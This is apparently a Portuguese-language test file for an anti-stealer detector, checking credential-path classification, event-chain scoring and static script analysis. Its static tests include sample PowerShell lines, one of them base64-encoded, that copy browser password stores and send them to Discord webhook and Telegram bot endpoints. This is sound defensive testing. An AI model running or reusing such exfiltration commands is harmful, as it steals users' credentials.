import test from "node:test";
import assert from "node:assert/strict";
import { classifyCredentialPath, isOwnerAccess, assessStealerActivity, staticStealerIndicators, confirmStealerFinding } from "../dist/anti-stealer.js";

// Fixtures sintéticas: só caminhos e eventos inventados. Nenhum ficheiro real é lido.
const CHROME = "C:\\Users\\demo\\AppData\\Local\\Google\\Chrome\\User Data";
const ev = (at, kind, extra = {}) => ({ at, pid: 4242, processPath: "C:\\Users\\demo\\AppData\\Local\\Temp\\upd4te.exe", kind, ...extra });

test("classifica armazenamentos de credenciais em Windows e Linux", () => {
  assert.equal(classifyCredentialPath(`${CHROME}\\Default\\Login Data`), "browser-passwords");
  assert.equal(classifyCredentialPath(`${CHROME}\\Default\\Network\\Cookies`), "browser-cookies");
  assert.equal(classifyCredentialPath(`${CHROME}\\Local State`), "browser-master-key");
  assert.equal(classifyCredentialPath("/home/demo/.mozilla/firefox/abc.default/logins.json"), "browser-passwords");
  assert.equal(classifyCredentialPath("C:\\Users\\demo\\AppData\\Roaming\\Telegram Desktop\\tdata\\key_datas"), "messenger-session");
  assert.equal(classifyCredentialPath("/home/demo/.ssh/id_ed25519"), "developer-secrets");
  assert.equal(classifyCredentialPath("/home/demo/.ssh/id_ed25519.pub"), null);
  assert.equal(classifyCredentialPath("C:\\Users\\demo\\Documents\\relatorio.docx"), null);
});

test("o browser a usar o próprio perfil não é suspeito", () => {
  assert.equal(isOwnerAccess("browser-passwords", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"), true);
  const events = [
    { at: 0, pid: 1, processPath: "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", kind: "file-read", target: `${CHROME}\\Default\\Login Data` },
    { at: 5, pid: 1, processPath: "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", kind: "file-read", target: `${CHROME}\\Local State` },
    { at: 9, pid: 1, processPath: "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", kind: "network-connect", host: "accounts.google.com", bytesOut: 500000 },
  ];
  assert.deepEqual(assessStealerActivity(events), []);
});

test("controlo benigno: git a usar as credenciais e ssh a ler a chave", () => {
  const events = [
    { at: 0, pid: 7, processPath: "/usr/bin/ssh", kind: "file-read", target: "/home/demo/.ssh/id_ed25519" },
    { at: 1, pid: 7, processPath: "/usr/bin/ssh", kind: "network-connect", host: "github.com", bytesOut: 90000 },
    { at: 2, pid: 8, processPath: "C:\\Program Files\\Git\\mingw64\\bin\\git.exe", kind: "file-read", target: "C:\\Users\\demo\\.git-credentials" },
  ];
  assert.deepEqual(assessStealerActivity(events), []);
});

test("um único acesso sem mais nenhuma ação fica só em observação", () => {
  const [f] = assessStealerActivity([{ at: 0, pid: 3, processPath: "C:\\Program Files\\Backup\\backup.exe", kind: "file-read", target: `${CHROME}\\Default\\Cookies` }]);
  assert.equal(f.verdict, "watch");
});

test("cadeia típica de stealer: chave + palavras-passe + arquivo + webhook", () => {
  const [f] = assessStealerActivity([
    ev(0, "file-read", { target: `${CHROME}\\Local State` }),
    ev(10, "file-copy", { target: `${CHROME}\\Default\\Login Data` }),
    ev(20, "file-read", { target: `${CHROME}\\Default\\Network\\Cookies` }),
    ev(30, "file-read", { target: "C:\\Users\\demo\\AppData\\Roaming\\Exodus\\exodus.wallet\\seed.seco" }),
    ev(40, "archive-create", { target: "C:\\Users\\demo\\AppData\\Local\\Temp\\out.zip" }),
    ev(50, "network-connect", { host: "discord.com", bytesOut: 2_000_000 }),
  ]);
  assert.equal(f.verdict, "likely-stealer");
  assert.ok(f.categories.includes("crypto-wallet"));
  assert.equal(f.evidence[0].engine, "behavior");
  assert.equal(f.evidence[0].strength, "strong");
  assert.ok(f.reasons.some((r) => r.includes("decifrar")));
});

test("assinatura válida não baixa a pontuação nem esconde o comportamento", () => {
  const chain = (signed) => assessStealerActivity([
    { ...ev(0, "file-read", { target: `${CHROME}\\Local State` }), signed },
    { ...ev(1, "file-copy", { target: `${CHROME}\\Default\\Login Data` }), signed },
    { ...ev(2, "archive-create", { target: "C:\\x.zip" }), signed },
    { ...ev(3, "network-connect", { host: "vendor.example", bytesOut: 900000 }), signed },
  ])[0];
  const a = chain(true), b = chain(false);
  assert.equal(a.score, b.score);
  assert.equal(a.verdict, b.verdict);
  assert.ok(a.reasons.some((r) => r.includes("não prova")));
});

test("sem exceção absoluta: o browser que copia o próprio cofre para fora e o envia é sinalizado", () => {
  const chrome = (at, kind, extra) => ({ at, pid: 9, processPath: "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", kind, ...extra });
  const [f] = assessStealerActivity([
    chrome(0, "file-copy", { target: `${CHROME}\\Default\\Login Data` }),
    chrome(1, "archive-create", { target: "C:\\Users\\demo\\AppData\\Local\\Temp\\a.zip" }),
    chrome(2, "network-connect", { host: "api.telegram.org", bytesOut: 300000 }),
  ]);
  assert.equal(f.ownerMisuse, true);
  assert.notEqual(f.verdict, "watch");
});

test("estados: observado, inferido e confirmado por outro motor", () => {
  const [watch] = assessStealerActivity([ev(0, "file-read", { target: `${CHROME}\\Default\\Cookies` })]);
  assert.equal(watch.stage, "observed");
  const [f] = assessStealerActivity([
    ev(0, "file-read", { target: `${CHROME}\\Local State` }),
    ev(1, "file-copy", { target: `${CHROME}\\Default\\Login Data` }),
    ev(2, "network-connect", { host: "discord.com", bytesOut: 10 }),
  ]);
  assert.equal(f.stage, "inferred");
  assert.equal(confirmStealerFinding(f, [{ engine: "yara", strength: "weak", label: "x" }]).stage, "inferred");
  const c = confirmStealerFinding(f, [{ engine: "clamav", strength: "strong", label: "Win.Trojan.Stealer" }]);
  assert.equal(c.stage, "confirmed");
  assert.equal(confirmStealerFinding(watch, [{ engine: "clamav", strength: "strong", label: "x" }]).stage, "observed");
});

test("eventos perdidos marcam a cobertura como parcial", () => {
  const [f] = assessStealerActivity([ev(0, "file-read", { target: `${CHROME}\\Default\\Login Data` })], { lostEvents: 12 });
  assert.equal(f.coverage, "partial");
  assert.ok(f.reasons.some((r) => r.includes("12")));
});

test("ações fora da janela de tempo não contam", () => {
  const [f] = assessStealerActivity([
    ev(0, "file-read", { target: `${CHROME}\\Default\\Login Data` }),
    ev(60 * 60_000, "network-connect", { host: "api.telegram.org", bytesOut: 10 }),
  ]);
  assert.equal(f.verdict, "watch");
});

test("estático: script que lê o perfil do browser e envia para um webhook", () => {
  const r = staticStealerIndicators(`$p = "$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Login Data"; Copy-Item $p $env:TEMP\\l.db; (New-Object Net.WebClient).UploadFile("https://discord.com/api/webhooks/0/x", "$env:TEMP\\l.db")`, "powershell");
  assert.equal(r.combination, "credential-exfiltration");
  assert.equal(r.evidence[0].strength, "strong");
});

test("estático: comando codificado também é avaliado depois de descodificado", () => {
  const inner = `Get-Content "$env:APPDATA\\Mozilla\\Firefox\\Profiles\\x\\logins.json" | Invoke-RestMethod -Uri https://api.telegram.org/botX/sendDocument -Method Post`;
  const b64 = Buffer.from(inner, "utf16le").toString("base64");
  const r = staticStealerIndicators(`powershell -NoProfile -EncodedCommand ${b64}`, "powershell");
  assert.equal(r.combination, "credential-exfiltration");
});

test("estático: documentação e scripts de backup sem envio ficam fracos ou vazios", () => {
  assert.equal(staticStealerIndicators("echo 'O Chrome guarda as palavras-passe em Login Data.'", "shell").combination, null);
  assert.deepEqual(staticStealerIndicators("rsync -a ~/Documents /mnt/backup/", "shell").categories, []);
  assert.equal(staticStealerIndicators("curl -d @relatorio.json https://example.invalid/api", "shell").combination, null);
});
